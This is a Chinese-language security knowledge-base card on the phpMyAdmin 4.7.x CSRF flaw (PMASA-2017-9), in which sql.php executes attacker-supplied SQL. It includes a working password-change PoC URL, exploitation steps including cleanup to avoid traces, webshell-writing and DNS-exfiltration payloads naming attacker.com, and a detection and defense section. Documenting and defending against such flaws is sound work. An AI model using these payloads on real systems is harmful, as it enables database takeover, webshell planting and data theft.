---
id: web-generic-csrf-phpmyadmin-47x-sql-query-get-arbitrary-sql
title: phpMyAdmin 4.7.x PMASA-2017-9：sql.php 的 sql_query GET 参数无 CSRF 校验，诱导登录管理员访问即执行任意 SQL
type: scenario
domain: web
path: web/generic/csrf
technique: phpmyadmin-sql-query-get-csrf-arbitrary-sql
tags:
- php
- phpmyadmin
- csrf
- xsrf
- arbitrary-sql
- mysql
- get
- outfile
- webshell
cve: []
affected_versions: 4.7.x（PMASA-2017-9，4.7.7 修复；原文靶机 4.7.6）
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1277
  verified_at: '2026-12-14T23:35:22+08:00'
  notes: 已对照原文与 44 张图片核对：PMASA-2017-9 页面（图42）明确 phpMyAdmin 4.7.x XSRF/CSRF、4.7.7 修复，靶机 phpMyAdmin 4.7.6（图44），sql.php?db=mysql&table=user&sql_query=SET password=PASSWORD('hongri') 触发成功（图46），affected_versions 与原文一致保留；正文其余为工具教程/DVWA/74cms 等已被既有卡覆盖的 skip
url: /docs/web/generic/csrf/web-generic-csrf-phpmyadmin-47x-sql-query-get-arbitrary-sql/
draft: false
kb_aliases:
- PMASA-2017-9
- phpMyAdmin CSRF
- phpMyAdmin 4.7.x XSRF
- sql.php sql_query CSRF
- phpMyAdmin 任意 SQL CSRF
- pma 改密 CSRF
---

## 一句话结论

phpMyAdmin 4.7.x（< 4.7.7，PMASA-2017-9）的 SQL 执行页 `sql.php` 对携带 `sql_query` 的 GET 请求缺少 CSRF Token 校验；攻击者把任意 SQL URL 编码进 `sql_query`，诱导已登录的 phpMyAdmin 用户访问短链/恶意页，就能以该用户的数据库权限静默执行 SQL——改密、写文件、拖库或清表，且响应无需回读（盲 CSRF）。

## 原理

- **入口与缺省校验**：`sql.php` 是 phpMyAdmin 执行 SQL 的页面，接受 `db`、`table`、`sql_query` 等参数并直接执行。4.7.x 中该 GET 路径没有校验 CSRF Token（PMASA-2017-9 的核心），导致一个可被跨站构造的 GET 请求即可触发 SQL 执行。
- **CSRF 为什么成立**：浏览器发起跨站 GET（图片、iframe、短链跳转、`<a>` 点击）时会自动携带目标站 Cookie；受害者登录 phpMyAdmin 后会话有效，服务端仅凭会话识别身份，于是把攻击者的 SQL 当作用户本人执行。
- **为什么危害高**：SQL 以登录用户的 DB 权限执行。phpMyAdmin 常见以 root/高权限连接数据库，此时可 `SET password=PASSWORD(...)` 改密、`SELECT ... INTO OUTFILE` 写 webshell、`LOAD_FILE` 读文件、经 DNS 外带数据、`DROP`/清空表等；即使权限较低，也能读取其可见的全部数据。
- **盲利用**：攻击者不需要读取响应，只需观察副作用（用新口令登录、访问落地的 webshell）即可确认成功；短链与“中奖”等诱导页可提高管理员点击率。

## 触发条件

- 目标为 phpMyAdmin 4.7.x（< 4.7.7，PMASA-2017-9），`/pma/` 或对应路径可访问。
- 受害者（管理员/数据库用户）已登录 phpMyAdmin 且会话未失效。
- 攻击者能诱导受害者访问攻击者控制的页面或短链（GET 请求即可）。
- 数据库账号具备相应权限（改密需对 `mysql.user` 的 UPDATE 或等价权限；写文件需 FILE 权限且 `secure_file_priv` 允许）。

## 利用步骤

1. 确认目标为 phpMyAdmin 4.7.x 且存在登录态页面（版本页/首页底部或 `phpinfo`）。
2. 设计 SQL，例如改当前用户口令：`SET password=PASSWORD('hongri')`；或写文件：`SELECT '<?php ... ?>' INTO OUTFILE '/var/www/html/x.php'`。
3. URL 编码进 `sql.php`：`/pma/sql.php?db=mysql&table=user&sql_query=<URL 编码的 SQL>`。
4. 用短链服务或诱导页投递链接，诱导已登录管理员的浏览器发起 GET。
5. 验证副作用：用新口令登录 phpMyAdmin、访问写入的文件、或从数据变化确认。
6. 清理：删除临时页面/短链，避免留痕。

## PoC

```text
# 改当前数据库用户密码（原文靶机 phpMyAdmin 4.7.6，已登录后访问即执行）
http://<target>/pma/sql.php?db=mysql&table=user&sql_query=SET%20password%20%3D%20PASSWORD(%27hongri%27)
```

说明：上例为 URL 编码后的 GET 形式，原文用短域名包装后诱导点击，页面返回 “MySQL returned an empty result set ... Query took 0.0003 seconds”，即 SQL 已被执行；`INTO OUTFILE`/DNS 外带等变体按数据库权限替换 `sql_query` 即可。原文还提到配合任意文件写、DNS 数据外带、清空全部表等利用面（属靶机页面列出的延伸，本文只演示改密）。

## 变体与关联

- **SQL 载荷变体**：改密、`INTO OUTFILE` 写 webshell、`LOAD_FILE` 读文件、`DROP`/`TRUNCATE` 破坏、基于 `LOAD_FILE(CONCAT('\\\\',(SELECT ...),'.attacker.com\\a'))` 的 DNS 外带。
- **投递变体**：短链、iframe、图片 `src`、`<a>` 点击；只要浏览器带 Cookie 发起 GET 即成立。
- **关联**：[[web-generic-csrf-missing-token-state-changing-endpoint]]（状态变更接口无 token 的通用模式）、[[web-generic-csrf-bagecms-admin-create-no-token-add-super-admin]]（后台无 token 操作 CSRF 的产品实例）。
- **边界**：4.7.7 已修复（加入 CSRF 校验）；受害者未登录/会话失效时无效；浏览器 SameSite 策略（该版本时代默认未针对跨站 GET 拦截）或代理隔离可能降低成功率；数据库权限不足时只能做其权限内操作。

## 检测与防御

- **修复**：升级 phpMyAdmin 到 4.7.7+（PMASA-2017-9 修复版本）；所有执行 SQL 的入口加入并校验 CSRF Token，避免用 GET 触发状态变更。
- **收缩面**：phpMyAdmin 不对公网开放，限制来源 IP/加 HTTP 认证；数据库连接使用最小权限账号（去掉 FILE、对 `mysql` 库的写权限、DROP 等）。
- **检测**：`sql.php` 出现 `sql_query=` 的 GET 请求（尤其外站 Referer、短链跳转）；同一会话在无页面交互情况下执行 SQL；数据库日志出现 `SET password`、`INTO OUTFILE`、`LOAD_FILE` 等异常语句；web 目录出现新文件。
- **浏览器侧**：启用 SameSite Cookie、部署 CSRF 防护扩展可降低此类 GET CSRF 风险。
